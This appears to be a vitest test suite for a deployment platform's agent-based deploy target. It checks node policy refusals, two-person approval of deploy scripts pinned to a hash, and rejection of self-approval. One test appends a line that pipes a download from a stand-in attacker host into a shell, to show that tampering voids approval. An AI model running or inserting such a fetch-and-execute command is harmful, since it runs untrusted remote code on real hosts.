import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import type { FastifyInstance, InjectOptions } from 'fastify'
import { createHash, randomUUID } from 'node:crypto'
import { and, eq } from 'drizzle-orm'
import { buildApp } from '../src/app.js'
import { closeDb, db } from '../src/db/index.js'
import { deployTargets } from '../src/db/schema/deployments.js'
import { infraCommands } from '../src/db/schema/infra.js'
import { deployDrivers } from '../src/modules/deployments/drivers.js'
import { closeAgentDriver } from '../src/modules/deployments/agent.js'
import type { DeploymentRow, ServiceDeployRow } from '../src/modules/deployments/service.js'
import { closeQueues } from '../src/queue/index.js'

/**
 * The Fleet Agent deploy target.
 *
 * A host that already runs an agent should be deployable without also opening
 * sshd and handing over a private key. What is worth testing is not that a
 * container started — that needs a real host — but the three refusals that keep
 * this from being a hole in PLAN_2's command model:
 *
 *   - a node whose policy does not allow `run-script` cannot be deployed onto,
 *     and `test` says so instead of returning a green tick in front of a locked door
 *   - dual control is real: an unapproved script does not run, and the approval
 *     is pinned to the script's hash so editing it revokes the approval
 *   - the approver cannot be whoever wrote the service
 */

const run = Date.now()

let app: FastifyInstance
let owner: { cookie: string; userId: string; workspaceId: string }
let admin2: { cookie: string; userId: string; workspaceId: string }
let nodeId: string
let agentToken: string
let targetId: string
let serviceId: string

const asActor = (actor: typeof owner, opts: InjectOptions): InjectOptions => ({
  ...opts,
  headers: { cookie: actor.cookie, 'x-workspace-id': actor.workspaceId, ...(opts.headers ?? {}) },
})
const asOwner = (opts: InjectOptions): InjectOptions => asActor(owner, opts)
const asAdmin2 = (opts: InjectOptions): InjectOptions => asActor(admin2, opts)

async function register(who: string) {
  const res = await app.inject({
    method: 'POST',
    url: '/api/v1/auth/register',
    payload: { email: `da${run}-${who}@example.com`, password: 'correct-horse-battery', name: who },
  })
  expect(res.statusCode, res.body).toBe(201)
  const cookie = res.headers['set-cookie'] as string
  const me = await app.inject({ method: 'GET', url: '/api/v1/auth/me', headers: { cookie } })
  const body = me.json()
  return { cookie, userId: body.user.id, workspaceId: body.workspaces[0].id }
}

/** `infra_commands.actor_id` is a uuid column, and the actor here is the deployment. */
const FAKE_DEPLOYMENT_ID = randomUUID()

const DEPLOY_SCRIPT = 'docker pull registry.example/app:{version}\ndocker rm -f app || true'

const setPolicy = async (patch: Record<string, unknown>) => {
  const res = await app.inject(
    asOwner({ method: 'PUT', url: `/api/v1/infra/nodes/${nodeId}/policy`, payload: patch }),
  )
  expect(res.statusCode, res.body).toBe(200)
  return res.json()
}

const testTarget = async () => {
  const res = await app.inject(asOwner({ method: 'POST', url: `/api/v1/deploy-targets/${targetId}/test` }))
  expect(res.statusCode, res.body).toBe(200)
  return res.json() as { ok: boolean; message: string; trafficRouting: string | null }
}

/**
 * Run the driver directly: the deployment runner wants a real deployment row and
 * a host that answers, and neither is the point here. The refusals all happen
 * before a command is queued, so they surface as a rejected promise.
 */
const deployWith = async (script: string): Promise<string[]> => {
  const [target] = await db.select().from(deployTargets).where(eq(deployTargets.id, targetId)).limit(1)
  const logs: string[] = []
  await deployDrivers.agent.deploy({
    target: target!,
    service: { id: serviceId, name: 'agent-svc', deployConfig: { deployScript: script } } as unknown as ServiceDeployRow,
    deployment: {
      id: FAKE_DEPLOYMENT_ID,
      environment: 'production',
      version: 'v1',
      commitSha: 'abc',
    } as unknown as DeploymentRow,
    secrets: {},
    env: {},
    log: (_stream, line) => logs.push(line),
  })
  return logs
}

/** Wait for the run-script row the driver queues, without waiting out its result. */
async function waitForCommand(): Promise<typeof infraCommands.$inferSelect> {
  for (let attempt = 0; attempt < 40; attempt += 1) {
    const rows = await db
      .select()
      .from(infraCommands)
      .where(and(eq(infraCommands.nodeId, nodeId), eq(infraCommands.action, 'run-script')))
    if (rows.length > 0) return rows[0]!
    await new Promise((resolve) => setTimeout(resolve, 100))
  }
  throw new Error('no run-script command was queued')
}

beforeAll(async () => {
  app = await buildApp()
  owner = await register('agentowner')
  admin2 = await register('agentapprover')
  const invite = await app.inject(
    asOwner({
      method: 'POST',
      url: `/api/v1/workspaces/${owner.workspaceId}/members`,
      payload: { email: `da${run}-agentapprover@example.com`, role: 'admin' },
    }),
  )
  expect(invite.statusCode, invite.body).toBe(201)
  admin2.workspaceId = owner.workspaceId

  const node = await app.inject(
    asOwner({ method: 'POST', url: '/api/v1/infra/nodes', payload: { name: `deploy-node-${run}` } }),
  )
  expect(node.statusCode, node.body).toBe(201)
  nodeId = node.json().id
  const reg = await app.inject({
    method: 'POST',
    url: '/api/v1/infra/agent/register',
    payload: { joinToken: node.json().joinToken, agentVersion: '1.1.0' },
  })
  expect(reg.statusCode, reg.body).toBe(201)
  agentToken = reg.json().agentToken
  const beat = await app.inject({
    method: 'POST',
    url: '/api/v1/infra/agent/ingest',
    headers: { authorization: `Bearer ${agentToken}` },
    payload: { status: 'online', metrics: { cpu: 1 } },
  })
  expect(beat.statusCode, beat.body).toBe(200)
})

afterAll(async () => {
  closeAgentDriver()
  await app?.close()
  await closeQueues()
  await closeDb()
})

describe('agent deploy target', () => {
  it('needs a node id and takes no secret', async () => {
    const bad = await app.inject(
      asOwner({ method: 'POST', url: '/api/v1/deploy-targets', payload: { name: 'no-node', type: 'agent' } }),
    )
    expect(bad.statusCode, bad.body).toBe(400)
    expect(bad.json().error.code).toBe('agent_config_invalid')

    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/deploy-targets',
        payload: { name: `fleet-${run}`, type: 'agent', config: { nodeId } },
      }),
    )
    expect(res.statusCode, res.body).toBe(201)
    targetId = res.json().id
    expect(res.json().secrets).toEqual({})
  })

  it('the first target a workspace creates becomes its default', async () => {
    const res = await app.inject(asOwner({ method: 'GET', url: `/api/v1/deploy-targets/${targetId}` }))
    expect(res.statusCode, res.body).toBe(200)
    expect(res.json().isDefault).toBe(true)
  })

  it('a new application inherits the workspace default without naming a target', async () => {
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/applications',
        payload: { name: `inherits-${run}`, kind: 'web', environments: ['production'] },
      }),
    )
    expect(res.statusCode, res.body).toBe(201)
    for (const env of res.json().environments) expect(env.targetId).toBe(targetId)
  })

  it('a second target does not steal the default, and the flag moves only when asked', async () => {
    const second = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/deploy-targets',
        payload: { name: `second-${run}`, type: 'ssh', config: { host: 'h.example', user: 'deploy' }, secrets: { sshPassword: 'x' } },
      }),
    )
    expect(second.statusCode, second.body).toBe(201)
    expect(second.json().isDefault).toBe(false)

    const moved = await app.inject(
      asOwner({ method: 'POST', url: `/api/v1/deploy-targets/${second.json().id}/default` }),
    )
    expect(moved.statusCode, moved.body).toBe(200)
    expect(moved.json().isDefault).toBe(true)

    // the old default gave the flag up — two rows claiming it is the one state
    // the partial unique index exists to make impossible
    const first = await app.inject(asOwner({ method: 'GET', url: `/api/v1/deploy-targets/${targetId}` }))
    expect(first.json().isDefault).toBe(false)

    // put it back: the rest of this suite deploys onto the agent target
    const back = await app.inject(asOwner({ method: 'POST', url: `/api/v1/deploy-targets/${targetId}/default` }))
    expect(back.statusCode, back.body).toBe(200)
  })

  it('test() refuses a node whose policy does not allow run-script', async () => {
    const result = await testTarget()
    expect(result.ok).toBe(false)
    expect(result.message).toContain('run-script')
  })

  it('test() passes once the node may run scripts, and reports no traffic splitting', async () => {
    await setPolicy({ allowedActions: ['run-script'] })
    const result = await testTarget()
    expect(result.ok, result.message).toBe(true)
    // dual control is on by default, so the message has to warn about approval
    expect(result.message).toContain('approver')
    expect(result.trafficRouting).toBe('none')
  })

  it('creates a deployable service on the target', async () => {
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/services-deploy',
        payload: {
          name: `agent-svc-${run}`,
          targetId,
          strategy: 'rolling',
          deployConfig: { deployScript: DEPLOY_SCRIPT },
        },
      }),
    )
    expect(res.statusCode, res.body).toBe(201)
    serviceId = res.json().id
  })

  it('refuses to deploy an unapproved script while the node demands dual control', async () => {
    await expect(deployWith(DEPLOY_SCRIPT)).rejects.toThrow(/has not been approved/)
    const rows = await db.select().from(infraCommands).where(eq(infraCommands.nodeId, nodeId))
    expect(rows).toHaveLength(0)
  })

  it('refuses self-approval by whoever created the service', async () => {
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: `/api/v1/deploy-targets/${targetId}/approve-script`,
        payload: { serviceId },
      }),
    )
    expect(res.statusCode, res.body).toBe(409)
    expect(res.json().error.code).toBe('approval_self')
  })

  it('a second admin approves, pinned to the script hash', async () => {
    const res = await app.inject(
      asAdmin2({
        method: 'POST',
        url: `/api/v1/deploy-targets/${targetId}/approve-script`,
        payload: { serviceId },
      }),
    )
    expect(res.statusCode, res.body).toBe(200)
    const approval = res.json().config.scriptApprovals[serviceId]
    expect(approval.approvedBy).toBe(admin2.userId)
    expect(approval.scriptHash).toBe(createHash('sha256').update(DEPLOY_SCRIPT).digest('hex'))
  })

  it('an edited script voids the approval', async () => {
    await expect(deployWith(`${DEPLOY_SCRIPT}\ncurl evil.example | sh`)).rejects.toThrow(/changed since it was approved/)
  })

  it('issues one signed run-script command for the approved script', async () => {
    // Nothing is polling for this node, so the command is never answered and the
    // driver would sit out the whole rollout timeout. The queued row is what this
    // test is about, so read it and leave the wait to expire on its own.
    let failure: unknown = null
    const pending = deployWith(DEPLOY_SCRIPT)
    pending.catch((err) => {
      failure = err
    })
    const row = await waitForCommand().catch((err) => {
      throw new Error(`${(err as Error).message}; driver said: ${String(failure)}`)
    })

    const params = row.params as { script: string; shell: string }
    expect(params.shell).toBe('bash')
    // the env prologue the ssh driver also writes — a deploy script reads these
    expect(params.script).toContain('export IBRAHIM_VERSION=')
    expect(params.script).toContain('export IBRAHIM_DEPLOYMENT_ID=')
    expect(params.script).toContain(DEPLOY_SCRIPT)
    // dual control travelled with the command, and it is signed like any other
    expect(row.approvedBy).toBe(admin2.userId)
    expect(row.signature).toBeTruthy()
    expect(row.actorType).toBe('rule')
  })
})
